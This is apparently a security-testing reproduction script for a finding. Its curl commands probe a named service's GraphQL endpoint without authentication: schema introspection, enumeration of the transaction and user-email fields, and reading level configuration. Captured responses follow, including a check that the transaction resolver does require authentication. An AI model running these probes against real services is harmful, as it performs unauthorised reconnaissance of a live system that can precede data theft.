#!/usr/bin/env bash
# gcbuying.com /transactions/graphql 匿名 GraphQL 内省 + 等级配置泄露 复现
# 用法：bash gcbuying_graphql_introspection.sh [HOST]
#   默认 HOST=api.gcbuying.com
set -u
HOST="${1:-api.gcbuying.com}"
URL="https://${HOST}/transactions/graphql"
CURL="curl -sk --noproxy * -X POST ${URL} -H content-type:application/json -w \n[HTTP %{http_code}]\n"

echo "==== 1) 内省开放判定 + query/mutation 名单 ===="
curl -sk --noproxy '*' -X POST "$URL" -H 'content-type: application/json' \
  -d '{"query":"{__schema{queryType{fields{name args{name}}} mutationType{fields{name}}}}"}' \
  -w '\n[HTTP %{http_code}]\n'

echo "==== 2) 高敏类型字段枚举 ===="
curl -sk --noproxy '*' -X POST "$URL" -H 'content-type: application/json' \
  -d '{"query":"{__type(name:\"Transaction\"){fields{name type{name kind ofType{name}}}} __type(name:\"UserInfo\"){fields{name}}}"}' \
  -w '\n[HTTP %{http_code}]\n'

echo "==== 3) 全部类型清单（可用来找隐藏 input/object） ===="
curl -sk --noproxy '*' -X POST "$URL" -H 'content-type: application/json' \
  -d '{"query":"{__schema{types{name kind fields{name}}}}"}' \
  -w '\n[HTTP %{http_code}]\n'

echo "==== 4) getAllLevels 未鉴权读取（业务配置） ===="
curl -sk --noproxy '*' -X POST "$URL" -H 'content-type: application/json' \
  -d '{"query":"{getAllLevels{level name threshold badge}}"}' \
  -w '\n[HTTP %{http_code}]\n'

echo "==== 5) 阴性对照：交易/PII resolver 是否真鉴权 ===="
curl -sk --noproxy '*' -X POST "$URL" -H 'content-type: application/json' \
  -d '{"query":"{getUserTransactions(pagination:{page:1,limit:3}){total data{_id user{email}}}}"}' \
  -w '\n[HTTP %{http_code}]\n'

# ---- 2026-11-11 05:30-05:34 UTC 实测回显（task#19 / finding 52）----
# 1) 200 {"data":{"__schema":{"queryType":{"fields":[
#      {"name":"getUserTransactions","args":[{"name":"filters"},{"name":"pagination"}]},
#      {"name":"getAllUserTransactions"},{"name":"getAnalytics"},
#      {"name":"getUserLevel"},{"name":"getAllLevels"}]},"mutationType":null}}}
# 2) Transaction 字段：_id/type/status/amount/amountInNGN/amountInUsd/txId/
#      providerSessionId/sourceCollection/user ；UserInfo 字段：_id/name/email
# 4) 200 {"data":{"getAllLevels":[
#      {"level":1,"name":"Trade Rookie","threshold":0,"badge":"🟢"},
#      {"level":2,"name":"Hustle Pro","threshold":500000},
#      {"level":3,"name":"Market Ninja","threshold":1500000},
#      {"level":4,"name":"Top Baron","threshold":2500000},
#      {"level":5,"name":"Vault Master","threshold":4000000,"badge":"🔴"}]}}
# 5) 200 {"errors":[{"message":"No value was provided for Authentication",
#      "extensions":{"code":"UNAUTHENTICATED","originalError":{"statusCode":401}}}],"data":null}